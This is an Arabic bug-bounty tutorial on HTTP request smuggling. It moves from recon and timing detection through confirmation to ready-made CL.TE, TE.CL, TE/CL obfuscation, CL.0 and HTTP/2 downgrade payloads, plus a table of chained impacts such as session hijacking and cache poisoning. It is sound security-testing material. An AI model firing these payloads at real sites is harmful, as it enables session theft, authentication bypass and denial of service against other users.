# 📦 تهريب طلبات HTTP (HTTP Request Smuggling) — الدليل الكامل

تهريب الطلبات من أخطر الثغرات وأعلاها مكافأةً لأنه **لا يحتاج إلى تفاعل الضحية**، ويستطيع **اختطاف طلبات مستخدمين آخرين** أو **تسميم الكاش** أو **تجاوز المصادقة** بالكامل. الثغرة موجودة فقط عندما يكون هناك **سلسلة Frontend → Backend** يختلفان في تحديد **أين ينتهي الطلب وأين يبدأ التالي**. إذا كان الهدف سيرفرًا واحدًا فقط، فلا توجد ثغرة — توقف عن الاختبار.

---

## 🔍 مرحلة الـ Recon: ماذا تبحث عنه قبل الاختبار

### 1. أثبت وجود سلسلة Frontend/Backend (أهم خطوة)

بدون سلسلة (Proxy/CDN → Origin، أو Load Balancer → App Server، أو Reverse Proxy → Backend)، **لا يمكن أن توجد ثغرة تهريب**. ابحث عن الإشارات التالية:

| الإشارة | كيف تكتشفها |
|---|---|
| `Via` header | `Via: 1.1 varnish`، `Via: 1.1 vegur` |
| `X-Cache` / `CF-Cache-Status` | `X-Cache: HIT/MISS`، `CF-Cache-Status: HIT` |
| اختلاف `Server` headers | `Server: cloudflare` في الأمام، `Server: nginx` في العمق |
| صفحات خطأ مختلفة | صفحة خطأ أمامية (Cloudflare 502) مختلفة عن خطأ الـ Origin العميق |
| `X-Served-By` | `X-Served-By: cache-XXX` (Fastly) |
| `X-Powered-By` | يظهر من الـ Backend فقط |

**اختبار سريع:** أرسل طلبًا إلى مسار عميق غير موجود، وافحص `Server` و`Via`:

```bash
curl -s -I "https://target.com/deep/nonexistent/path" | grep -iE "server|via|x-cache|x-served-by"
```

إذا رأيت سلسلة، انتقل للخطوة التالية. إذا لم ترَ، جرّب مسارات أخرى — بعض الـ Proxies لا تضيف `Via` ولكن يظل هناك انقسام.

### 2. افحص سلوك الـ Frontend مع CL + TE

أرسل طلبًا يحتوي على **كل من `Content-Length` و `Transfer-Encoding`** وراقب كيف يرد الـ Frontend:

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 13
Transfer-Encoding: chunked

0
```

- **إذا ردّ `400 Bad Request`** فورًا → الـ Frontend يرفض الازدواج، والثغرة غالبًا غير موجودة (أو محمية).
- **إذا ردّ `200` أو `403` أو أي استجابة أخرى** → الـ Frontend قبل الطلب، وهذا مؤشر قوي على وجود **Parsing Discrepancy** محتمل.

### 3. اختبر الـ Timing (الطريقة الآمنة للكشف)

أفضل طريقة عامة للكشف هي إرسال طلبات تسبب **تأخيرًا زمنيًا** إذا كانت الثغرة موجودة.

**اختبار CL.TE (الأكثر أمانًا — ابدأ به):**

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Transfer-Encoding: chunked
Content-Length: 4

1
A
X
```

الـ Frontend يستخدم `Content-Length` فيمرر جزءًا فقط من الطلب. الـ Backend يستخدم `Transfer-Encoding`، يعالج أول Chunk ثم **ينتظر Chunk التالي** الذي لن يأتي → **تأخير زمني**.

**اختبار TE.CL (فقط إذا فشل CL.TE):**

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Transfer-Encoding: chunked
Content-Length: 6

0
X
```

الـ Frontend يستخدم `TE` فيمرر جزءًا فقط. الـ Backend يستخدم `CL`، يتوقع المزيد من المحتوى، **ينتظر** → **تأخير زمني**.

> ⚠️ **تحذير:** اختبار TE.CL قد يعطّل مستخدمين آخرين إذا كان الموقع مصابًا بـ CL.TE. ابدأ دائمًا بـ **CL.TE**， وإذا لم ينجح، انتقل إلى TE.CL.

### 4. اختبر TE.TE (Obfuscation)

كلا السيرفرين يدعمان `Transfer-Encoding`، لكن أحدهما يمكن **خداعه** ليتجاهلها عبر تشويه قيمة الترويسة:

```http
Transfer-Encoding: chunked
Transfer-Encoding: x
```

```http
Transfer-Encoding: chunked
Transfer-encoding: chunked
```

```http
Transfer-Encoding: chunked
Transfer-Encoding: [tab]chunked
```

```http
Transfer-Encoding: chunked
Transfer-Encoding: chunked
```

```http
Transfer-Encoding: xchunked
```

الهدف: أحد السيرفرين (الأمامي أو الخلفي) يتجاهل الترويسة المشوهة بينما الآخر يعالجها → **Desync**。

### 5. اكتشف متغيرات إضافية (للمتقدمين)

- **CL.0:** الـ Backend يتجاهل `Content-Length` تمامًا → يمكن تهريب Request كامل داخل Body طلب آخر.
- **H2.CL / H2.TE:** الـ Frontend يتحدث HTTP/2 مع الـ Backend، والـ Backend يدعم HTTP/1.1 فقط → **Protocol Downgrade Desync**.
- **0.CL:** الـ Frontend يتجاهل `Content-Length` (0.CL) كما في CVE-2025-55315 (ASP.NET Kestrel، مكافأة $10K).

---

## ✅ التأكيد: كيف تثبت أن الثغرة حقيقية

**التأخير الزمني وحده ليس دليلًا.** كثير من التقارير تُرفض لأن الصياد أثبت فقط تأخيرًا، لا تأثيرًا فعليًا. يجب أن تثبت **أن طلبك المهرب يؤثر على طلب آخر** — وتفضل أن يكون طلبًا **موجّهًا لنفسك** (Self-Targeted) لتجنب إيذاء المستخدمين.

### الطريقة القاطعة: Differential Response Confirmation

فكرة التأكيد: أرسل **طلبين متتاليين** — طلب "هجوم" يهرب Prefix، وطلب "عادي" يجب أن يتأثر بذلك Prefix.

**الخطوة 1 — أرسل طلب الهجوم (CL.TE):**

```http
POST /search HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 49
Transfer-Encoding: chunked

e
q=smuggling&x=
0

GET /404 HTTP/1.1
Foo: x
```

**الخطوة 2 — أرسل طلبًا عاديًا فورًا بعده على نفس الاتصال:**

```http
POST /search HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 11

q=smuggling
```

**ماذا يحدث إذا كانت الثغرة موجودة؟** الـ Backend يعتبر السطرين الأخيرين من الطلب الأول (`GET /404 HTTP/1.1` و `Foo: x`) بداية الطلب التالي. فيصبح الطلب العادي مشوهًا:

```http
GET /404 HTTP/1.1
Foo: xPOST /search HTTP/1.1
Host: vulnerable-website.com
...
```

لأن الـ URL أصبح `/404` غير موجود، يرد السيرفر بـ **`404` بدلًا من `200`** — وهذا يؤكد أن طلبك أثر على الطلب التالي.

### الطريقة الأقوى (والأنظف): Nonce-Tagged Self-Request

بدلًا من `/404`، استخدم **Nonce فريدًا** (قيمة عشوائية) واحقنه في Prefix موجّه لنفسك:

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 123
Transfer-Encoding: chunked

0

GET /?nonce=UNIQUE123 HTTP/1.1
X-Ignore: X
```

ثم أرسل طلبًا عاديًا لنفسك على نفس الاتصال. إذا عادت استجابتك **موسومة بـ `UNIQUE123`**، فهذا دليل قاطع على أن الـ Prefix الذي هربته أصبح جزءًا من طلبك التالي.

### False Positives شائعة يجب تجنبها

| السبب | لماذا ليس ثغرة |
|---|---|
| سيرفر واحد فقط (بدون سلسلة) | لا يوجد Frontend/Backend للـ Desync |
| الـ Frontend يرفض CL+TE بـ `400` | محمي أو مُعاير (Mitigated) |
| تأخير زمني بدون تأثير على طلب آخر | قد يكون مجرد Timeout عادي — **ليس تأكيدًا** |
| HTTP/2 من الطرف إلى الطرف | يزيل غموض HTTP/1.1 (اختبر H2 Downgrade منفصلًا) |
| ضوضاء كاش مشتركة تبدو كتسميم | اربط التأثير بـ Nonce الخاص بك وكرر الاختبار |

---

## 🧪 الـ Payloads وتقنيات الاستغلال

### 1. الهجمات الأساسية: CL.TE و TE.CL

**CL.TE (الأشيع):**

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

الـ Frontend يرى `CL: 13` فيمرر حتى نهاية `SMUGGLED`. الـ Backend يرى `TE: chunked`، يعالج `0` (نهاية الطلب)، فيعتبر `SMUGGLED` بداية الطلب التالي.

**TE.CL:**

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0
```

الـ Frontend يرى `TE` فيمرر الكل. الـ Backend يرى `CL: 3` فيقرأ 3 بايت فقط (`8\r\n`)، ويعتبر `SMUGGLED` بداية الطلب التالي.

### 2. تشويه TE (TE.TE Obfuscation)

عندما يدعم السيرفران `TE`، استخدم **Obfuscation** لجعل أحدهما يتجاهلها:

```http
Transfer-Encoding: chunked
Transfer-Encoding: x
```

```http
Transfer-Encoding: chunked
Transfer-encoding: chunked
```

```http
Transfer-Encoding: chunked
Transfer-Encoding: chunked
```

```http
Transfer-Encoding: chunked
Transfer-Encoding: [tab]chunked
```

```http
Transfer-Encoding: chunked
Transfer-Encoding: xchunked
```

**القاعدة:** أحد السيرفرين يتجاهل الترويسة المشوهة (يعتبرها غير صالحة)، والآخر يعالجها → **Desync**.

### 3. تشويه CL (CL Obfuscation)

```http
Content-Length: 13
Content-Length: 0
```

```http
Content-Length: 13
Content-Length: 13, 13
```

```http
Content-Length: +13
```

بعض الـ Frontends تقبل القيمة الأولى، والـ Backend يقبل الثانية → **انقسام**.

### 4. CL.0 — التهريب الكامل

الـ Backend يتجاهل `Content-Length` تمامًا. أرسل طلبًا كاملًا داخل Body طلب آخر:

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 100

GET /admin HTTP/1.1
Host: target.com
X: Y
```

### 5. H2.CL / H2.TE — Desync عبر HTTP/2 Downgrade

الـ Frontend يتحدث HTTP/2، والـ Backend يدعم HTTP/1.1 فقط. عند الـ Downgrade، تُترجم ترويسات H2 إلى H1، وتنشأ فجوة:

```http
:method: POST
:path: /
content-length: 0
transfer-encoding: chunked
```

(بصيغة HTTP/2، مع `TE: chunked` و `CL: 0` معًا → عند التحويل إلى H1، قد يقبل الـ Backend `TE` بينما الـ Frontend اعتمد `CL: 0`).

### 6. استغلالات ما بعد التأكيد (Chaining)

بعد تأكيد الـ Desync، يمكنك السلسلة نحو تأثيرات عالية القيمة:

| الهدف | التقنية |
|---|---|
| **تجاوز المصادقة / ACL** | هرب `GET /admin` كـ Prefix — الـ Frontend يوافق على طلب، والـ Backend ينفذ آخر |
| **سرقة جلسات المستخدمين** | هرب Prefix يجعل الطلب التالي للضحية يُعاد توجيهه إلى نطاقك أو يعكس Cookie في استجابة تراها |
| **تسميم الكاش** | هرب Prefix يسبب Redirect أو 404 قابلًا للتخزين — يمكن تسميم الكاش لجميع المستخدمين |
| **CPDoS (Cache Poisoned Denial of Service)** | هرب Prefix يسبب خطأً (400/404) يُخزَّن → تعطيل الصفحة للمستخدمين |
| **SSRF** | هرب Prefix مع `Host` داخلي أو URL مطلق → الوصول لخدمات داخلية |

---

## 📋 جدول مرجعي سريع

| النوع | الـ Payload الأساسي | ماذا يحدث |
|---|---|---|
| **CL.TE** | `CL: 13` + `TE: chunked` + `0\r\n\r\nSMUGGLED` | Frontend يحترم CL، Backend يحترم TE |
| **TE.CL** | `CL: 3` + `TE: chunked` + `8\r\nSMUGGLED\r\n0` | Frontend يحترم TE، Backend يحترم CL |
| **TE.TE** | `TE: chunked` + `TE: x` | أحد الطرفين يتجاهل TE المشوهة |
| **CL obfuscation** | `CL: 13` + `CL: 0` | أحد الطرفين يقبل الأولى، الآخر الثانية |
| **CL.0** | `CL: 100` + `GET /admin...` في الـ Body | Backend يتجاهل CL تمامًا |
| **H2.CL/H2.TE** | HTTP/2 مع `TE: chunked` + `CL: 0` | Downgrade يخلق فجوة |

---

## 🧠 النموذج الذهني النهائي

| | **Cache Poisoning** | **Cache Deception** | **Request Smuggling** |
|---|---|---|---|
| من يرسل الطلب الخبيث | المهاجم | الضحية | المهاجم |
| من يتأثر | جميع المستخدمين | الضحية فقط | **مستخدمون آخرون (طلباتهم التالية)** |
| الشرط الأساسي | Unkeyed Input ينعكس | Path Confusion + Cache Rule | **Frontend/Backend Parsing Discrepancy** |
| التأثير الأقصى | XSS/Redirect | تسريب PII | **اختطاف جلسات / تجاوز مصادقة / تسميم كاش** |

### خطواتك العملية عند كل هدف

1. **هل توجد سلسلة Frontend/Backend؟** → افحص `Via`، `Server`، `X-Cache`، وصفحات الخطأ.
2. **هل الـ Frontend يرفض CL+TE؟** → إذا `400`، الثغرة غالبًا محمية. إذا لا، واصل.
3. **اختبر CL.TE بالـ Timing أولًا** → تأخير = مؤشر، وليس تأكيدًا.
4. **أكّد بـ Differential Response أو Nonce** → أرسل طلبين، وتأكد أن طلبك أثر على التالي.
5. **اربط التأثير بـ Nonce خاص بك** → لتجنب False Positives وضوضاء الكاش.
6. **استغل بأمان** → Self-Targeted أولًا، ثم Cache Poisoning أو ACL Bypass في نطاق مسموح.
7. **إذا أثبتت التأثير على طلب آخر (ولو كان طلبك أنت من جلسة منفصلة)** → **لديك تقرير قوي**.

> ⚠️ **تحذير أخير:** تهريب الطلبات يؤذي **مستخدمين آخرين**. في برامج المكافآت، أثبت الثغرة بـ **Nonce موجّه لنفسك** أو Prefix غير مدمّر، ولا تعترض بيانات مستخدمين حقيقيين أو تعطّل الخدمة.